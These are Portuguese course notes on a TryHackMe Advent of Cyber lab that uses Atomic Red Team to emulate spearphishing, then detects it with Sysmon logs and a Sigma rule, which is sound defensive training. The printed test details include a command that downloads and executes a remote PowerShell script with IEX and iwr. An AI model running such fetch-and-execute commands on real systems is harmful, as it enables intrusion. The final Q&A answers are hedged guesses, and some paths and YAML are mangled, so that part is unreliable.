---
tipo: curso
notion_id: 1c3b843c69aa81f2bc7ed9f701a3faaa
fonte_url: https://app.notion.com/p/1c3b843c69aa81f2bc7ed9f701a3faaa
titulo_original: '4'
caminho_original:
- GDS Defence
- Cursos
- Advent of Cyber 2024
- Desafios
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:39:22.940Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/pratica
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Advent of Cyber 2024/Desafios/4 1c3b843c69aa81f2bc7ed9f701a3faaa.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Advent of Cyber 2024
modulo: Aulas e materiais
---
# Advent of Cyber 2024 - 4

[[14 - Red Team e avaliação de segurança/Cursos/Advent of Cyber 2024/00 - Curso - Advent of Cyber 2024#Aulas e materiais|Advent of Cyber 2024]]

Nome: I’m all atomic inside!
Team: Purple

# The Story

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5fc2847e1bbebc03aa89fbf2/room-content/5fc2847e1bbebc03aa89fbf2-1730709355879.png)

O SOC-mas está chegando! E a cidade de Warewille começou os preparativos para o grande evento.

Glitch, um engenheiro de SOC-mas talentoso e discreto, teve a sensação de que as celebrações deste ano seriam diferentes. Com ameaças iminentes, ele decidiu reforçar as defesas de segurança da cidade. Silenciosa e meticulosamente, Glitch começou a fortificar as defesas de segurança, implementando um firewall protetor, corrigindo vulnerabilidades e acessando endpoints para aplicar patches de segurança. Enquanto trabalhava incansavelmente, ele deixou "pistas" — pequenos rastros de sua atividade.

Sem conhecer as boas intenções de Glitch, a equipe de SOC identificou anomalias: logs indicando acessos administrativos, elevações de privilégios, sistemas corrigidos apresentando comportamentos diferentes e ferramentas de segurança disparando alertas. A equipe de SOC interpretou erroneamente as modificações no sistema como sinais de uma ameaça interna ou de um atacante mal-intencionado e decidiu iniciar uma investigação utilizando o framework **Atomic Red Team**.

![](https://assets.tryhackme.com/additional/aoc2024/gifs/AoC-Day-4-Atomic-Red-Animation.gif)

## **Objetivos de Aprendizado**

- Aprender a identificar técnicas maliciosas usando o framework **MITRE ATT&CK**.
- Aprender a utilizar os testes do **Atomic Red Team** para conduzir simulações de ataques.
- Entender como criar regras de alerta e detecção a partir dos testes de ataque.

## **Conectando-se à Máquina**

Antes de prosseguir, revise as perguntas no cartão de conexão abaixo.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1730733634851.png)

Click on the green **Start Machine** button below to start the virtual machine and wait 1-2 minutes for the system to boot completely in a split-screen view.

If the virtual machine isn't visible, use the blue **Show Split View** button at the top of the page.

Additionally, if you wish to connect to the machine via RDP, use the credentials below:

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/63588b5ef586912c7d03c4f0/room-content/be629720b11a294819516c1d4e738c92.png)

| **Username** | Administrator |
| --- | --- |
| **Password** | Emulation101! |
| **IP** | 10.10.230.59 |

A máquina virtual possui o **Atomic Red Team** e o **Sysmon** instalados. Isso nos permitirá emular um ataque utilizando TTPs (Táticas, Técnicas e Procedimentos) descritos no framework **MITRE ATT&CK**.

---

## **Lacunas de Detecção**

Embora seja o sonho utópico de qualquer analista blue team detectar todos os ataques ou etapas de uma cadeia de ataque, raramente isso é possível. Essa é uma realidade enfrentada por todas as equipes blue: existem lacunas nas suas detecções. Mas não se preocupe! Essas lacunas não precisam ser do tamanho de buracos negros; há medidas que podemos tomar para reduzi-las.

As lacunas de detecção geralmente existem por dois motivos principais:

- **A segurança é um jogo de gato e rato.** Conforme aumentamos nossa capacidade de detecção, os atacantes e as equipes red encontram novas formas astutas de evitar serem detectados. Precisamos estudar essas técnicas inovadoras e atualizar nossas assinaturas e regras de alerta para identificar essas novas táticas.
- **A linha entre comportamento anômalo e esperado é muito tênue e, às vezes, se sobrepõe significativamente.** Por exemplo, digamos que somos uma empresa baseada nos EUA. Esperamos que quase todos os nossos logins venham de endereços IP nos EUA. Um dia, recebemos um evento de login vindo de um IP na UE, o que seria uma anomalia. Contudo, também pode ser o CEO da empresa viajando a negócios. Esse é um exemplo onde comportamentos normais e maliciosos se entrelaçam, dificultando a criação de regras de detecção precisas sem gerar muitos falsos positivos.

As equipes blue refinam e melhoram constantemente suas regras de detecção para fechar as lacunas causadas pelos motivos acima. Vamos explorar como isso pode ser feito!

---

## **Ataques Cibernéticos e a Cadeia de Morte**

Antes de criarmos novas regras de detecção, é necessário discutir alguns tópicos importantes. O primeiro é a **Cadeia de Morte Cibernética (Cyber Kill Chain)**. Todos os ataques cibernéticos seguem um processo relativamente padronizado, bem explicado pela **Unified Cyber Kill Chain**:

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/6093e17fa004d20049b6933e/room-content/ddd4bddb2db2285c3e42eef4c35b6211.png)

Como analistas blue, seria ideal prevenir todos os ataques logo no início da cadeia de morte, já na fase de reconhecimento, impedindo completamente os atacantes. No entanto, como discutido anteriormente, isso não é viável. O objetivo, então, muda ligeiramente. Se não conseguimos detectar e prevenir o atacante em uma fase específica da cadeia, o objetivo passa a ser realizar detecções em todas as fases da cadeia de forma que, mesmo havendo lacunas em uma fase, essas sejam cobertas em uma etapa posterior. O objetivo é garantir que possamos identificar o atacante antes da última fase, a execução do objetivo final.

## **MITRE ATT&CK**

Um framework popular para entender as diferentes técnicas e táticas realizadas pelos atores de ameaça ao longo da cadeia de morte é o [**MITRE ATT&CK framework**](https://attack.mitre.org/). O framework é uma coleção de táticas, técnicas e procedimentos que foram observados em uso por atores de ameaça reais. Ele fornece uma [**ferramenta de navegação**](https://mitre-attack.github.io/attack-navigator/) onde essas TTPs podem ser investigadas:

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/6093e17fa004d20049b6933e/room-content/6093e17fa004d20049b6933e-1730831075861.png)

No entanto, o framework discute essas TTPs de maneira teórica. Mesmo que saibamos que temos uma lacuna para uma TTP específica, não sabemos exatamente como testar a lacuna ou fechá-la. É aí que entram os **Atomics**!

---

## **Atomic Red**

A biblioteca **Atomic Red Team** é uma coleção de casos de teste de red team que estão mapeados para o **MITRE ATT&CK framework**. A biblioteca é composta por testes simples que podem ser executados por qualquer equipe blue para testar lacunas de detecção e ajudar a fechá-las. A biblioteca também suporta automação, permitindo que as técnicas sejam executadas automaticamente. No entanto, também é possível executá-las manualmente.

---

## **Dropping the Atomic**

McSkidy tem uma ideia vaga do que aconteceu com a "máquina comprometida". Parece que alguém tentou usar o Atomic Red Team para emular um ataque em um dos nossos sistemas sem permissão. O perpetrador também não limpou os artefatos do teste. Vamos dar uma olhada no que aconteceu.

---

## **Running an Atomic**

McSkidy suspeita que o suposto atacante usou a técnica do MITRE ATT&CK [**T1566.001 Spearphishing**](https://attack.mitre.org/techniques/T1566/001/) com um anexo. Vamos recriar a emulação do ataque realizada pelo suposto atacante e, em seguida, procurar pelos artefatos criados.

Abra o prompt do PowerShell como administrador e acompanhe os passos conosco. Vamos começar dando uma olhada rápida na página de ajuda. Digite o comando **`Get-Help Invoke-Atomictest`**. Você deve ver a saída abaixo:

Administrador: WindowsPowerShell

```powershell
PS C:\Users\Administrator> Get-Help Invoke-Atomictest
NAME
    Invoke-AtomicTest

SYNTAX
    Invoke-AtomicTest [-AtomicTechnique] <string[]> [-ShowDetails] [-ShowDetailsBrief] [-TestNumbers <string[]>]
    [-TestNames <string[]>] [-TestGuids <string[]>] [-PathToAtomicsFolder <string>] [-CheckPrereqs]
    [-PromptForInputArgs] [-GetPrereqs] [-Cleanup] [-NoExecutionLog] [-ExecutionLogPath <string>] [-Force] [-InputArgs<hashtable>] [-TimeoutSeconds <int>] [-Session <PSSession[]>] [-Interactive] [-KeepStdOutStdErrFiles]
    [-LoggingModule <string>] [-WhatIf] [-Confirm]  [<CommonParameters>]

ALIASES
    None

REMARKS
    None
```

A ajuda acima apenas exibe os parâmetros disponíveis sem explicações detalhadas. Embora a maioria dos nomes dos parâmetros seja autoexplicativa, vejamos um resumo dos parâmetros que usaremos neste tutorial:

| **Parâmetro** | **Explicação** | **Exemplo de Uso** |
| --- | --- | --- |
| **`-AtomicTechnique`** | Define a técnica que você deseja emular. Pode-se usar o nome completo da técnica ou o valor "TXXXX". Este parâmetro pode ser omitido. | **`Invoke-AtomicTest -AtomicTechnique T1566.001`** |
| **`-ShowDetails`** | Mostra os detalhes de cada teste incluído no Atomic. | **`Invoke-AtomicTest T1566.001 -ShowDetails`** |
| **`-ShowDetailsBrief`** | Exibe apenas o título de cada teste incluído no Atomic. | **`Invoke-AtomicTest T1566.001 -ShowDetailsBrief`** |
| **`-CheckPrereqs`** | Verifica se todos os componentes necessários estão presentes para o teste. | **`Invoke-AtomicTest T1566.001 -CheckPrereqs`** |
| **`-TestNames`** | Define os testes que você deseja executar usando o nome completo do teste Atomic. | **`Invoke-AtomicTest T1566.001 -TestNames "Download Macro-Enabled Phishing Attachment"`** |
| **`-TestGuids`** | Define os testes que você deseja executar usando o identificador exclusivo do teste. | **`Invoke-AtomicTest T1566.001 -TestGuids 114ccff9-ae6d-4547-9ead-4cd69f687306`** |
| **`-TestNumbers`** | Define os testes que você deseja executar usando o número do teste. O escopo está limitado à técnica Atomic. | **`Invoke-AtomicTest T1566.001 -TestNumbers 2,3`** |
| **`-Cleanup`** | Executa os comandos de limpeza configurados para reverter o estado da máquina ao normal. | **`Invoke-AtomicTest T1566.001 -TestNumbers 2 -Cleanup`** |

---

### **Nosso Primeiro Comando**

Agora podemos construir nosso primeiro comando com base nos parâmetros disponíveis. Queremos obter mais informações sobre o que acontece exatamente ao testar a Técnica **T1566.001**. Para isso, devemos incluir o nome da técnica sobre a qual queremos informações e, em seguida, adicionar a flag **`-ShowDetails`** ao comando.

O comando que construímos é:

**`Invoke-AtomicTest T1566.001 -ShowDetails`**

Este comando exibe os detalhes de todos os testes incluídos na técnica Atomic **T1566.001**.

**Detalhes do Teste Atomic T1566.001**

```powershell
PS C:\Users\Administrator> Invoke-AtomicTest T1566.001 -ShowDetails
PathToAtomicsFolder = C:\Tools\AtomicRedTeam\atomics

[********BEGIN TEST*******]
Technique: Phishing: Spearphishing Attachment T1566.001
Atomic Test Name: Download Macro-Enabled Phishing Attachment
Atomic Test Number: 1
Atomic Test GUID: 114ccff9-ae6d-4547-9ead-4cd69f687306
Description: This atomic test downloads a macro enabled document from the Atomic Red Team GitHub repository, simulating
an end user clicking a phishing link to download the file. The file "PhishingAttachment.xlsm" is downloaded to the %temp
% directory.

Attack Commands:
Executor: powershell
ElevationRequired: False
Command:
$url = 'http://localhost/PhishingAttachment.xlsm'
Invoke-WebRequest -Uri $url -OutFile $env:TEMP\PhishingAttachment.xlsm

Cleanup Commands:
Command:
Remove-Item $env:TEMP\PhishingAttachment.xlsm -ErrorAction Ignore
[!!!!!!!!END TEST!!!!!!!]

[********BEGIN TEST*******]
Technique: Phishing: Spearphishing Attachment T1566.001
Atomic Test Name: Word spawned a command shell and used an IP address in the command line
Atomic Test Number: 2
Atomic Test GUID: cbb6799a-425c-4f83-9194-5447a909d67f
Description: Word spawning a command prompt then running a command with an IP address in the command line is an indiciat
or of malicious activity. Upon execution, CMD will be lauchned and ping 8.8.8.8

Attack Commands:
Executor: powershell
ElevationRequired: False
Command:
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
IEX (iwr "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1204.002/src/Invoke-MalDoc.ps1" -UseBasicParsing)
$macrocode = "   Open `"#{jse_path}`" For Output As #1`n   Write #1, `"WScript.Quit`"`n   Close #1`n   Shell`$ `"ping 8.8.8.8`"`n"
Invoke-MalDoc -macroCode $macrocode -officeProduct "#{ms_product}"
Command (with inputs):
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
IEX (iwr "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1204.002/src/Invoke-MalDoc.ps1" -UseBasicParsing)
$macrocode = "   Open `"C:\Users\Public\art.jse`" For Output As #1`n   Write #1, `"WScript.Quit`"`n   Close #1`n   Shell`$ `"ping 8.8.8.8`"`n"
Invoke-MalDoc -macroCode $macrocode -officeProduct "Word"

Cleanup Commands:
Command:
Remove-Item #{jse_path} -ErrorAction Ignore
Command (with inputs):
Remove-Item C:\Users\Public\art.jse -ErrorAction Ignore

Dependencies:
Description: Microsoft Word must be installed
Check Prereq Command:
try {
  New-Object -COMObject "#{ms_product}.Application" | Out-Null
  $process = "#{ms_product}"; if ( $process -eq "Word") {$process = "winword"}
  Stop-Process -Name $process
  exit 0
} catch { exit 1 }
Check Prereq Command (with inputs):
try {
  New-Object -COMObject "Word.Application" | Out-Null
  $process = "Word"; if ( $process -eq "Word") {$process = "winword"}
  Stop-Process -Name $process
  exit 0
} catch { exit 1 }
Get Prereq Command:
Write-Host "You will need to install Microsoft #{ms_product} manually to meet this requirement"
Get Prereq Command (with inputs):
Write-Host "You will need to install Microsoft Word manually to meet this requirement"
[!!!!!!!!END TEST!!!!!!!]
```

A saída acima está claramente dividida em várias partes, cada uma correspondente a um teste. Vamos examinar que tipo de informações é fornecido em um teste, usando como exemplo o teste que desejamos executar:

| **Chave** | **Valor** | **Descrição** |
| --- | --- | --- |
| **Technique** | Phishing: Spearphishing Attachment T1566.001 | Nome completo da técnica do **MITRE ATT&CK** que será testada. |
| **Atomic Test Name** | Download Macro-Enabled Phishing Attachment | Nome descritivo do tipo de teste que será executado. |
| **Atomic Test Number** | 1 | Número atribuído ao teste, usado para especificar qual teste executar. |
| **Atomic Test GUID** | 114ccff9-ae6d-4547-9ead-4cd69f687306 | ID exclusivo do teste, usado para especificar qual teste executar. |
| **Description** | Este teste baixa um documento habilitado com macros do repositório do Atomic Red Team no GitHub, simulando um usuário final clicando em um link de phishing para baixar o arquivo. O arquivo "PhishingAttachment.xlsm" é baixado para o diretório `%temp%`. | Explica detalhadamente o que o teste fará. |
| **Attack Commands** | **Executor:** PowerShell |  |
| **ElevationRequired:** False |  |  |
| **Command:** |  |  |
| `$url = 'http://localhost/PhishingAttachment.xlsm'` |  |  |
| `Invoke-WebRequest -Uri $url -OutFile $env:TEMP.xlsm` | Fornece uma visão geral dos comandos executados durante o teste, incluindo o executor desses comandos e os privilégios necessários. Também ajuda a determinar onde procurar artefatos no Windows Event Viewer. |  |
| **Cleanup Commands** | **Command:** |  |
| `Remove-Item $env:TEMP.xlsm -ErrorAction Ignore` | Comandos para reverter o estado da máquina ao original. |  |
| **Dependencies** | Não são necessários recursos adicionais. | Recursos que devem estar presentes na máquina de teste para executar o teste. |

---

## **Phishing: Spearphishing Attachment T1566.001 Emulado**

Vamos continuar e executar o primeiro teste da técnica **T1566.001**. Antes de realizar a emulação, precisamos garantir que todos os recursos necessários estão disponíveis para que o teste seja bem-sucedido. Para verificar isso, adicionamos a flag **`-CheckPrereq`** ao comando. O comando será algo como:

**`Invoke-AtomicTest T1566.001 -TestNumbers 1 -CheckPrereq`**

Este comando usa os dados incluídos na seção "dependencies" dos detalhes do teste para verificar se todos os recursos necessários estão presentes. Ao analisar as dependências do teste 1 da técnica **T1566.001**, nenhum recurso adicional é necessário. Se rodarmos o mesmo comando para o teste 2, será informado que o **Microsoft Word** precisa estar instalado, como mostrado abaixo.

**Administrador:** WindowsPowerShell

```powershell
PS C:\Users\Administrator> Invoke-AtomicTest T1566.001 -TestNumbers 2 -CheckPrereq
PathToAtomicsFolder = C:\Tools\AtomicRedTeam\atomics

CheckPrereq's for: T1566.001-2 Word spawned a command shell and used an IP address in the command line
Prerequisites not met: T1566.001-2 Word spawned a command shell and used an IP address in the command line
[*] Microsoft Word must be installed

Try installing prereq's with the -GetPrereqs switch
```

Agora que verificamos as dependências, vamos continuar com a emulação. Execute o seguinte comando para iniciar a emulação: **`Invoke-AtomicTest T1566.001 -TestNumbers 1`**, e você deverá obter a seguinte saída:

Executando o Teste Atomic T1566.001

```powershell
PS C:\Users\Administrator> Invoke-AtomicTest T1566.001 -TestNumbers 1
PathToAtomicsFolder = C:\Tools\AtomicRedTeam\atomics

Executing test: T1566.001-1 Download Macro-Enabled Phishing Attachment
Done executing test: T1566.001-1 Download Macro-Enabled Phishing Attachment
```

Com base na saída, podemos determinar que o teste foi executado com sucesso. Agora podemos analisar os logs no **Visualizador de Eventos do Windows** para encontrar Indicadores de Ataque e Compromisso.

---

## **Detectando o Atomic**

Agora que executamos o teste **T1566.001 Atomic**, podemos procurar entradas de log que apontem para este ataque emulado. Para isso, utilizaremos os logs de eventos do Windows. Esta máquina possui o [**Sysmon**](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) instalado. O **System Monitor (Sysmon)** nos fornece informações detalhadas sobre a criação de processos, conexões de rede e alterações no tempo de criação de arquivos.

Para facilitar a identificação dos eventos criados durante esta emulação, primeiro limparemos os arquivos do teste anterior, executando o comando:

```powershell
Invoke-AtomicTest T1566.001 -TestNumbers 1 -cleanup
```

### **Limpar Logs do Sysmon**

1. Abra o **Visualizador de Eventos** clicando no ícone na barra de tarefas ou pesquisando no menu Iniciar.
2. Navegue até:**`Applications and Services => Microsoft => Windows => Sysmon => Operational`**.
3. Clique com o botão direito em **`Operational`** no lado esquerdo da tela e selecione **`Clear Log`**. Confirme clicando em **`Clear`**.

---

### **Executar a Emulação Novamente**

Agora que limpamos os arquivos e os logs do Sysmon, executaremos novamente a emulação com o comando:

```powershell
Invoke-AtomicTest T1566.001 -TestNumbers 1
```

**Saída esperada:**

```
PathToAtomicsFolder = C:\Tools\AtomicRedTeam\atomics

Executing test: T1566.001-1 Download Macro-Enabled Phishing Attachment
Done executing test: T1566.001-1 Download Macro-Enabled Phishing Attachment
```

---

### **Analisar os Novos Eventos**

1. Volte ao **Visualizador de Eventos**.
2. Clique com o botão direito no log **Operational** no lado esquerdo da tela e selecione **`Refresh`**.
3. Ordene a tabela pela coluna **Data e Hora** para organizar os eventos em ordem cronológica (do mais antigo ao mais recente).

**Eventos de Interesse:**

- **Evento 1**: Um processo foi criado no PowerShell para executar o comando:
    
    ```powershell
    "powershell.exe" & {$url = 'http://localhost/PhishingAttachment.xlsm' Invoke-WebRequest -Uri $url -OutFile $env:TEMP\PhishingAttachment.xlsm}
    ```
    
- **Evento 2**: Um arquivo foi criado com o nome **PhishingAttachment.xlsm**.

---

### **Analisar os Detalhes dos Eventos**

1. Clique em cada evento para ver os detalhes.
2. Vá para a aba **Details** e visualize os dados em **EventData** em um formato legível.

Os dados destacados são valiosos para resposta a incidentes e criação de regras de alerta.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1730736581670.png)

Navegue até o diretório **`C:\Users\Administrator\AppData\Local\Temp\`** e abra o arquivo **`PhishingAttachment.txt`**. A flag contida no arquivo é a resposta para a questão 1. Certifique-se de responder à pergunta agora, pois o comando de limpeza excluirá este arquivo.

Para limpar os artefatos da emulação de spearphishing, execute o seguinte comando:

```powershell
Invoke-AtomicTest T1566.001-1 -cleanup
```

Agora que sabemos quais artefatos foram criados durante essa emulação, podemos utilizá-los para criar regras de alerta personalizadas. Na próxima seção, exploraremos esse tópico mais a fundo.

---

## **Criando Alertas para o Atomic**

No parágrafo anterior, identificamos múltiplos **Indicadores de Compromisso (IoCs)** nos logs do Sysmon. Podemos usar essas informações para criar regras de detecção que serão integradas em ferramentas como **EDR**, **SIEM**, **IDS**, etc. Essas ferramentas permitem a importação de regras de detecção personalizadas. Alguns dos formatos mais comuns incluem **Yara**, **Sigma**, **Snort** e outros.

Vamos nos concentrar no evento que contém a linha de comando **`Invoke-WebRequest`**:

```powershell
"powershell.exe" & {$url = 'http://localhost/PhishingAttachment.xlsm' Invoke-WebRequest -Uri $url -OutFile $env:TEMP\PhishingAttachment.xlsm}
```

### **Componentes do Artefato para a Regra Sigma**

- **`Invoke-WebRequest`**: Este comando não é comumente executado por scripts legítimos em segundo plano.
- **`$url = 'http://localhost/PhishingAttachment.xlsm'`**: Atores de ameaça frequentemente usam domínios específicos para hospedar seus payloads. Incluir o URL malicioso na regra Sigma pode ajudar a detectar este domínio específico.
- **`PhishingAttachment.xlsm`**: Nome do payload malicioso baixado e salvo no sistema. Podemos incluir este nome na regra Sigma.

```
title: Detect PowerShell Invoke-WebRequest and File Creation of PhishingAttachment.xlsm
  id: 1
  description: Detects the usage of Invoke-WebRequest to download PhishingAttachment.xlsm and the creation of the file PhishingAttachment.xlsm.
 status: experimental
  author: TryHackMe
  logsource:
    category: process_creation
    product: windows
    service: sysmon
  detection:
   selection_invoke_webrequest:
      EventID: 1
      CommandLine|contains:
        - 'Invoke-WebRequest'
        - 'http://localhost/PhishingAttachment.xlsm'

    selection_file_creation:
      EventID: 11  # Sysmon Event ID for File Creation
      TargetFilename|endswith: '\PhishingAttachment.xlsm'

    condition: selection_invoke_webrequest or selection_file_creation
  falsepositives:
    - Legitimate administration activity may use Invoke-WebRequest, and legitimate Excel files may be created with similar names.
  level: high
  tags:
    - attack.t1071.001   # Web Service - Application Layer Protocol
    - attack.t1059.001   # PowerShell
    - attack.t1105       # Ingress Tool Transfer
    - attack.t1566.001   # Spearphishing Attachment
```

### **Perguntas e Respostas**

1. **Qual foi a flag encontrada no arquivo `.txt` localizado no mesmo diretório que o artefato PhishingAttachment.xlsm?**
    - Navegue para o diretório:Abra o arquivo **`PhishingAttachment.txt`** para encontrar a flag.
        
        ```
        C:\Users\Administrator\AppData\Local\Temp\
        ```
        
2. **Qual ID da técnica do ATT&CK seria nosso ponto de interesse?**
    - A técnica de interesse seria relacionada a ransomware. Geralmente, para ransomware, investigamos técnicas como **T1486** (Data Encrypted for Impact).
3. **Qual ID da sub-técnica do ATT&CK foca no Windows Command Shell?**
    - A sub-técnica é **T1059.003** (Command and Scripting Interpreter: Windows Command Shell).
4. **Qual é o nome do Teste Atomic a ser simulado?**
    - O nome pode variar, mas para ransomware em um ambiente Windows, um teste comum é **"Encrypt Files Using Built-In Tools"**.
5. **Qual é o nome do arquivo usado no teste?**
    - O nome do arquivo será especificado no teste emulado. Provavelmente será algo como **`EncryptedSampleFile.txt`**.
6. **Qual é a flag encontrada neste Teste Atomic?**
    - Após executar o teste, navegue para o local indicado pelo artefato no teste e abra o arquivo de saída gerado para encontrar a flag.

---

### **Passos Detalhados para Realizar o Desafio**

1. **Executar o Teste Atomic de Ransomware**
    - Identifique o teste relevante para ransomware, geralmente sob o ID **T1486**. Verifique os detalhes usando:
        
        ```powershell
        Invoke-AtomicTest T1486 -ShowDetails
        ```
        
    - Verifique as dependências:
        
        ```powershell
        Invoke-AtomicTest T1486 -CheckPrereq
        ```
        
    - Execute o teste:
        
        ```powershell
        Invoke-AtomicTest T1486 -TestNumbers 1
        ```
        
2. **Analisar Artefatos Criados**
    - Após a execução, use o **Event Viewer** para procurar eventos gerados, especialmente logs do **Sysmon**.
    - Identifique o arquivo resultante no diretório especificado pelo teste.
3. **Extração de Flag**
    - Navegue até o diretório especificado no teste e abra o arquivo relevante para encontrar a flag.

---

### **Criação de Regras de Detecção**

- Baseado nos artefatos encontrados, crie uma regra personalizada para detectar padrões relacionados a ataques de ransomware. Por exemplo:
    - Comandos de criptografia no PowerShell.
    - Modificação em massa de arquivos em diretórios críticos.

Use essas informações para responder as questões e melhorar as defesas contra ransomware no ambiente SOC-mas!
